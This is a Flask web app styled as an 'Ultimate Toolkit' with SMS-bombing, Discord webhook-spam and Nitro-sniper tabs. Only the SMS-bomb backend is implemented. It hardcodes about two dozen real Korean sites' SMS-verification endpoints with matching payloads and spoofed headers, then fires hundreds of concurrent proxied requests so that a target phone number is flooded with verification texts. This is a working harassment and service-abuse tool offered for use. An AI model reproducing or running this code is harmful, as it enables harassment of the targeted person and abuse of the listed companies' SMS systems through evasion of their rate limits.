from flask import Flask, request, jsonify, render_template_string, Response
import asyncio
import aiohttp
import random
import re
import os
from urllib.parse import urlencode

app = Flask(__name__)

RUNNING_STATE = {"sms": False, "webhook": False, "nitro": False}

HTML = """
<!DOCTYPE html>
<html lang="ko">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Ultimate Toolkit 6767</title>
<style>
    body { background-color: #111; color: #fff; font-family: system-ui, sans-serif; margin: 0; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
    .container { width: 100%; max-width: 440px; padding: 20px; box-sizing: border-box; }
    h1 { font-size: 24px; text-align: center; margin-bottom: 20px; color: #ff2d2d; text-shadow: 0 0 10px #ff2d2d; }
    .tabs { display: flex; margin-bottom: 20px; border-bottom: 1px solid #333; }
    .tab { flex: 1; text-align: center; padding: 10px; cursor: pointer; color: #888; font-weight: bold; }
    .tab.active { color: #ff2d2d; border-bottom: 2px solid #ff2d2d; }
    .tab-content { display: none; }
    .tab-content.active { display: block; }
    .input-group { margin-bottom: 15px; }
    label { display: block; margin-bottom: 5px; font-size: 14px; color: #aaa; }
    input, textarea { width: 100%; padding: 12px; background-color: #222; border: 1px solid #333; border-radius: 6px; color: #fff; font-size: 16px; box-sizing: border-box; outline: none; }
    textarea { height: 80px; resize: none; font-family: monospace; font-size: 12px; }
    input:focus, textarea:focus { border-color: #ff2d2d; box-shadow: 0 0 8px rgba(255, 45, 45, 0.5); }
    .btn-group { display: flex; gap: 10px; }
    .btn { flex: 1; padding: 14px; background-color: #ff2d2d; color: #fff; border: none; border-radius: 6px; font-size: 16px; font-weight: bold; cursor: pointer; transition: 0.3s; text-shadow: 0 0 5px #fff; }
    .btn:hover { background-color: #e60000; box-shadow: 0 0 20px rgba(255, 45, 45, 0.8); }
    .btn:active { background-color: #cc0000; }
    .btn:disabled { background-color: #555; cursor: not-allowed; box-shadow: none; text-shadow: none; }
    .btn-stop { background-color: #333; border: 1px solid #ff2d2d; color: #ff2d2d; display: none; text-shadow: none; }
    .btn-stop:hover { background-color: #ff2d2d; color: #fff; }
    .terminal { margin-top: 20px; background-color: #000; border: 1px solid #ff2d2d; border-radius: 6px; padding: 10px; height: 250px; overflow-y: auto; font-family: monospace; font-size: 12px; color: #0f0; white-space: pre-wrap; box-shadow: 0 0 15px rgba(255, 45, 45, 0.3); }
</style>
</head>
<body>
    <div class="container">
        <h1>Ultimate Toolkit 6767</h1>
        <div class="tabs">
            <div class="tab active" onclick="switchTab('sms')">SMS Bomb</div>
            <div class="tab" onclick="switchTab('webhook')">Webhook</div>
            <div class="tab" onclick="switchTab('nitro')">Nitro Sniper</div>
        </div>

        <div id="sms" class="tab-content active">
            <div class="input-group"><label>Target Phone</label><input type="text" id="phone" placeholder="01012345678"></div>
            <div class="input-group"><label>Request Count</label><input type="number" id="sms_count" value="300"></div>
            <div class="input-group"><label>Proxies (유료 프록시만 넣어라 - 10개 정도)</label><textarea id="proxies" placeholder="user:pass@45.38.187.97:6814"></textarea></div>
            <div class="btn-group">
                <button class="btn" id="sms-btn" onclick="runSSE('sms', '/api/sms_stream', {phone: document.getElementById('phone').value, count: document.getElementById('sms_count').value, proxies: document.getElementById('proxies').value})">Execute</button>
                <button class="btn btn-stop" id="sms-stop" onclick="stopTool('sms')">STOP</button>
            </div>
        </div>

        <div id="webhook" class="tab-content">
            <div class="input-group"><label>Webhook URL</label><input type="text" id="webhook_url" placeholder="https://discord.com/api/webhooks/..."></div>
            <div class="input-group"><label>Message</label><input type="text" id="webhook_msg" value="6767"></div>
            <div class="input-group"><label>Request Count</label><input type="number" id="webhook_count" value="50"></div>
            <div class="btn-group">
                <button class="btn" id="webhook-btn" onclick="runTool('webhook', '/api/webhook', {url: document.getElementById('webhook_url').value, msg: document.getElementById('webhook_msg').value, count: document.getElementById('webhook_count').value})">Execute</button>
                <button class="btn btn-stop" id="webhook-stop" onclick="stopTool('webhook')">STOP</button>
            </div>
        </div>

        <div id="nitro" class="tab-content">
            <div class="input-group"><label>Your Discord Token</label><input type="text" id="nitro_token" placeholder="MTE..."></div>
            <div class="input-group"><label>Channel ID to Snipe</label><input type="text" id="nitro_channel" placeholder="1234567890"></div>
            <div class="btn-group">
                <button class="btn" id="nitro-btn" onclick="runTool('nitro', '/api/nitro', {token: document.getElementById('nitro_token').value, channel: document.getElementById('nitro_channel').value})">Start</button>
                <button class="btn btn-stop" id="nitro-stop" onclick="stopTool('nitro')">STOP</button>
            </div>
        </div>
        <div class="terminal" id="log">Ready...</div>
    </div>

    <script>
        let evtSource = null;
        function switchTab(tabId) {
            document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
            document.querySelectorAll('.tab-content').forEach(c => c.classList.remove('active'));
            event.target.classList.add('active');
            document.getElementById(tabId).classList.add('active');
            document.getElementById('log').innerText = 'Ready...';
        }

        function runSSE(tool, endpoint, data) {
            const logBox = document.getElementById('log');
            const runBtn = document.getElementById(tool + '-btn');
            const stopBtn = document.getElementById(tool + '-stop');
            
            logBox.innerText = 'Starting... (프록시 연결 중)';
            runBtn.disabled = true; runBtn.innerText = "Running...";
            stopBtn.style.display = 'block';

            // 쿼리 파라미터로 데이터 전송 (SSE는 POST 안됨)
            const params = new URLSearchParams(data).toString();
            evtSource = new EventSource(endpoint + '?' + params);

            evtSource.onmessage = function(e) {
                // 줄바꿈 처리
                logBox.innerText += "\\n" + e.data.replace(/\\\\n/g, '\\n');
                logBox.scrollTop = logBox.scrollHeight;
            };

            evtSource.onerror = function() {
                evtSource.close();
                logBox.innerText += "\\n[-] 로그 스트림 종료됨.";
                runBtn.disabled = false; runBtn.innerText = "Execute"; 
                stopBtn.style.display = 'none';
            };
        }

        // 웹훅/니트로용 (일반 POST)
        async function runTool(tool, endpoint, data) {
            const logBox = document.getElementById('log');
            const runBtn = document.getElementById(tool + '-btn');
            const stopBtn = document.getElementById(tool + '-stop');
            logBox.innerText = 'Starting...';
            runBtn.disabled = true; runBtn.innerText = "Running...";
            stopBtn.style.display = 'block';
            try {
                const res = await fetch(endpoint, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(data) });
                const result = await res.json();
                if (res.ok) { logBox.innerText = result.log; } else { logBox.innerText = `[-] Error: ${result.error}`; }
            } catch (err) { logBox.innerText = `[-] Network Error: ${err.message}`; }
            finally { 
                runBtn.disabled = false; runBtn.innerText = "Execute"; 
                stopBtn.style.display = 'none';
            }
        }

        async function stopTool(tool) {
            if(evtSource) { evtSource.close(); evtSource = null; }
            document.getElementById('log').innerText += "\\n[!] 중지 요청 보냄...";
            await fetch('/api/stop/' + tool, { method: 'POST' });
        }
    </script>
</body>
</html>
"""

def split_phone(phone):
    clean = re.sub(r'[^0-9]', '', phone)
    return {
        "plain": clean,
        "dashed": f"{clean[:3]}-{clean[3:7]}-{clean[7:]}",
        "p1": clean[:3],
        "p2": clean[3:7],
        "p3": clean[7:]
    }

ENDPOINTS = [
    {"name": "mimi", "url": "https://www.miminemarket.com/Mypage/SendSmsTokenNum", "method": "POST", "type": "json", "payload": lambda p: {"sc_type": "6", "sc_htel1": p['p1'], "sc_htel2": p['p2'], "sc_htel3": p['p3']}, "success": lambda r, t: r == 200 and '"result":"ok"' in t},
    {"name": "noble", "url": "https://www.nnoble.co.kr/html/_include/send_sms.php", "method": "POST", "type": "form", "payload": lambda p: {"phone": p['dashed'], "type": "join"}, "success": lambda r, t: r == 200},
    {"name": "iamhere", "url": "https://www.iamhere.co.kr/member/hp_auth.asp", "method": "POST", "type": "form", "payload": lambda p: {"hp": p['plain'], "isTeacher": "1"}, "success": lambda r, t: r == 200},
    {"name": "oasis", "url": lambda p: f"https://www.oasis.co.kr/join/sendOtp/{p['plain']}", "method": "GET", "type": "none", "payload": lambda p: {}, "success": lambda r, t: r == 200},
    {"name": "shopma", "url": "https://www.shopma.net/memjoin/epwsend.asp", "method": "POST", "type": "form", "payload": lambda p: {"phone": p['dashed'], "gub": "pe", "mobEm": "0", "cjumin1": "2011-01-01", "cname": ""}, "success": lambda r, t: r == 200},
    {"name": "motnany", "url": "https://asia-northeast3-motnanymarket.cloudfunctions.net/motnanyApi/auth/phone", "method": "POST", "type": "json", "payload": lambda p: {"phoneNumber": p['plain']}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.motnany.com", "Referer": "https://www.motnany.com/"}},
    {"name": "farmerstore", "url": "https://www.farmerstore88.com/Mypage/SendSmsTokenNum", "method": "POST", "type": "json", "payload": lambda p: {"sc_type": "5", "sc_htel1": p['p1'], "sc_htel2": p['p2'], "sc_htel3": p['p3']}, "success": lambda r, t: r == 200 and '"result":"ok"' in t, "headers": {"Origin": "https://www.farmerstore88.com", "Referer": "https://www.farmerstore88.com/"}},
    {"name": "kurly", "url": "https://api.kurly.com/member/proxy/member-main/v1/member/sign-up/send/auth-code", "method": "POST", "type": "json", "payload": lambda p: {"mobileNumber": p['plain']}, "success": lambda r, t: r in (200, 204), "headers": {"Origin": "https://www.kurly.com"}},
    {"name": "encp", "url": "https://shop-api.e-ncp.com/authentications", "method": "POST", "type": "json", "payload": lambda p: {"notiAccount": p['plain'], "memberNo": None, "usage": "JOIN", "memberName": "", "type": "SMS"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.e-ncp.com", "Referer": "https://www.e-ncp.com/"}},
    {"name": "eyoumall", "url": lambda p: f"https://www.eyoumall.co.kr/shop/member/join_chk.php?type=hp_chk&sms_phone={p['plain']}", "method": "GET", "type": "none", "payload": lambda p: {}, "success": lambda r, t: r == 200, "headers": {"Referer": "https://www.eyoumall.co.kr/", "Origin": "https://www.eyoumall.co.kr"}},
    {"name": "uglyus", "url": "https://api.uglyus.co.kr/users/send-validation", "method": "POST", "type": "json", "payload": lambda p: {"phone": p['plain']}, "success": lambda r, t: r in (200, 201), "headers": {"Origin": "https://uglyus.co.kr", "Referer": "https://uglyus.co.kr/"}},
    {"name": "8dogam", "url": "https://api.8dogam.com/web/verifications/sms", "method": "POST", "type": "json", "payload": lambda p: {"phoneNumber": p['plain']}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.8dogam.com", "Referer": "https://www.8dogam.com/"}},
    {"name": "idus", "url": "https://www.idus.com/v2/api/aggregator/v1/user/cellphone/authentication", "method": "POST", "type": "json", "payload": lambda p: {"cellphone": p['dashed'], "from_seller": "0", "only_auth": "1", "platform": "web"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.idus.com", "Referer": "https://www.idus.com/"}},
    {"name": "snaps", "url": "https://kr-www-api.snaps.com/v1/account/user/join/certificate/sms", "method": "POST", "type": "json", "payload": lambda p: {"cellPhoneNumber": p['dashed']}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.snaps.com", "Referer": "https://www.snaps.com/"}},
    {"name": "fruitsfamily", "url": "https://web-server.production.fruitsfamily.com/graphql", "method": "POST", "type": "json", "payload": lambda p: {"operationName": "requestIdentificationV2", "query": "query requestIdentificationV2($phone: String!) {\n  requestIdentificationV2(phone: $phone)\n}", "variables": {"phone": p['plain']}}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.fruitsfamily.com", "Referer": "https://www.fruitsfamily.com/"}},
    {"name": "boribori", "url": "https://apix.boribori.co.kr/member/auth/nonMem", "method": "POST", "type": "json", "payload": lambda p: {"phone": p['dashed'], "siteCd": "2", "countryCd": "001", "langCd": "001", "deviceCd": "001", "mandM": "b_bori_pc_seo"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.boribori.co.kr", "Referer": "https://www.boribori.co.kr/"}},
    {"name": "giftishow", "url": lambda p: f"https://mobilecs.giftishow.co.kr/user/sendAuthNum?user_tel_num={p['plain']}", "method": "GET", "type": "none", "payload": lambda p: {}, "success": lambda r, t: r == 200, "headers": {"Referer": "https://www.giftishow.co.kr/", "Origin": "https://www.giftishow.co.kr"}},
    {"name": "goobneshop", "url": "https://api.goobneshop.co.kr/api/public/phone/auth/member/send", "method": "POST", "type": "json", "payload": lambda p: {"phoneNumber": p['plain']}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.goobneshop.co.kr", "Referer": "https://www.goobneshop.co.kr/"}},
    {"name": "ikea", "url": "https://kr.accounts.ikea.com/cim/kr/ko/v2/passwordless/start", "method": "POST", "type": "json", "payload": lambda p: {"flow": "PWDLESS_LOGIN_PHONE", "username": p['plain'], "consumer": "OWF", "phoneNumber": f"+82{p['plain'][1:]}"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.ikea.com", "Referer": "https://www.ikea.com/kr/ko/"}},
    {"name": "wingeat", "url": "https://api.wingeat.com/api/auth/sms/send", "method": "POST", "type": "json", "payload": lambda p: {"phone": p['plain']}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.wingeat.com", "Referer": "https://www.wingeat.com/"}},
    {"name": "wivismall", "url": "https://www.wivismall.com/customer/certno/send", "method": "POST", "type": "json", "payload": lambda p: {"cellPhnno": p['dashed'], "certnoSendGb": "JOIN", "certType": "MOBILE"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.wivismall.com", "Referer": "https://www.wivismall.com/"}},
    {"name": "posty", "url": "https://posty.kr/api/graphql/SendMobileAuthenticationToken", "method": "POST", "type": "json", "payload": lambda p: {"query": "mutation SendMobileAuthenticationToken($input: SendMobileAuthenticationTokenInput!) { sendMobileAuthenticationToken(input: $input) }", "variables": {"input": {"mobile_number": p['plain']}}}, "success": lambda r, t: r == 200 and "errors" not in t, "headers": {"Origin": "https://posty.kr", "Referer": "https://posty.kr/auth/authenticate-mobile"}},
    {"name": "lookpin", "url": "https://api.lookpin.co.kr/api/v3/sms-auth", "method": "POST", "type": "json", "payload": lambda p: {"phone_number": p['plain'], "app_hash": None, "country_code": None}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.lookpin.co.kr", "Referer": "https://www.lookpin.co.kr/", "lookpin-app-version": "2.18.18", "lookpin-platform": "Web-Renewal"}},
    {"name": "frip", "url": "https://identity.frip.co.kr/validation/phone/request", "method": "POST", "type": "json", "payload": lambda p: {"mobileNumber": p['plain']}, "success": lambda r, t: r in (200, 201), "headers": {"Origin": "https://www.frip.co.kr", "Referer": "https://www.frip.co.kr/"}},
    {"name": "cjonstyle", "url": "https://mapi.cjonstyle.com/api/member/join/sendSmsAuthNo", "method": "POST", "type": "json", "payload": lambda p: {"hpNo": p['plain']}, "success": lambda r, t: r == 200},
    {"name": "gmarket", "url": "https://member.gmarket.co.kr/member/join/smsAuthSend.do", "method": "POST", "type": "form", "payload": lambda p: {"hpNum": p['plain']}, "success": lambda r, t: r == 200}
]

def run_sms_stream(phone, count, proxy_text):
    async def generate():
        raw_proxies = [p.strip() for p in proxy_text.split('\n') if p.strip()]
        if not raw_proxies:
            yield "data: [-+] 에러: 유료 프록시를 최소 1개 이상 입력해주세요.\\n\\n"
            return

        p = split_phone(phone)
        # 프록시 1개당 3발씩 동시 타격 (동시 요청 수 폭발)
        sem = asyncio.Semaphore(len(raw_proxies) * 3)
        tasks = []
        completed = 0

        async with aiohttp.ClientSession() as session:
            async def send_one(i, ep):
                nonlocal completed
                if not RUNNING_STATE["sms"]: return
                async with sem:
                    if not RUNNING_STATE["sms"]: return
                    proxy_raw = random.choice(raw_proxies)
                    proxy = f"http://{proxy_raw}"
                    
                    try:
                        headers = {
                            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36",
                            "Accept": "application/json, text/plain, */*"
                        }
                        if "headers" in ep: headers.update(ep["headers"])
                        
                        url = ep["url"](p) if callable(ep["url"]) else ep["url"]
                        payload = ep["payload"](p)
                        
                        req_type = ep.get("type", "json")
                        if req_type == "json":
                            headers["Content-Type"] = "application/json"
                            kwargs = {"json": payload}
                        elif req_type == "form":
                            headers["Content-Type"] = "application/x-www-form-urlencoded"
                            kwargs = {"data": urlencode(payload)}
                        else:
                            kwargs = {"params": payload}

                        # 타임아웃 3초
                        if ep["method"] == "GET":
                            async with session.get(url, headers=headers, proxy=proxy, timeout=3, **kwargs) as r:
                                status = r.status
                                text = (await r.read()).decode('utf-8', errors='ignore')
                        else:
                            async with session.post(url, headers=headers, proxy=proxy, timeout=3, **kwargs) as r:
                                status = r.status
                                text = (await r.read()).decode('utf-8', errors='ignore')

                        is_success = ep["success"](status, text)
                        
                        completed += 1
                        if is_success:
                            yield f"data: [+] {completed}/{count} [{ep['name']}] 진짜 성공! (문자 확인)\\n\\n"
                        else:
                            # 429나 403만 출력하고 나머지는 숨김
                            if status in (403, 429):
                                yield f"data: [-] {completed} [{ep['name']}] Failed: {status}\\n\\n"
                            else:
                                yield f"data: . \\n\\n" # 진짜 실패는 점 하나만 찍어서 렉 줄임
                    except:
                        completed += 1
                        yield f"data: . \\n\\n" # 에러도 점 하나

            # 400개 비동기 작업 시작
            tasks = [asyncio.create_task(send_one(i, random.choice(ENDPOINTS))) for i in range(int(count))]
            
            for task in asyncio.as_completed(tasks):
                res = await task
                if res:
                    yield res

    return Response(generate(), mimetype='text/event-stream')

# 웹훅, 니트로는 기존 그대로
@app.route('/')
def index(): return render_template_string(HTML)

@app.route('/api/sms_stream', methods=['GET'])
def api_sms_stream():
    phone = request.args.get('phone')
    count = request.args.get('count')
    proxies = request.args.get('proxies', '')
    RUNNING_STATE["sms"] = True
    return run_sms_stream(phone, count, proxies)

@app.route('/api/stop/<tool>', methods=['POST'])
def api_stop(tool):
    if tool in RUNNING_STATE:
        RUNNING_STATE[tool] = False
        return jsonify({"status": "stopping"})
    return jsonify({"error": "invalid tool"}), 400

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
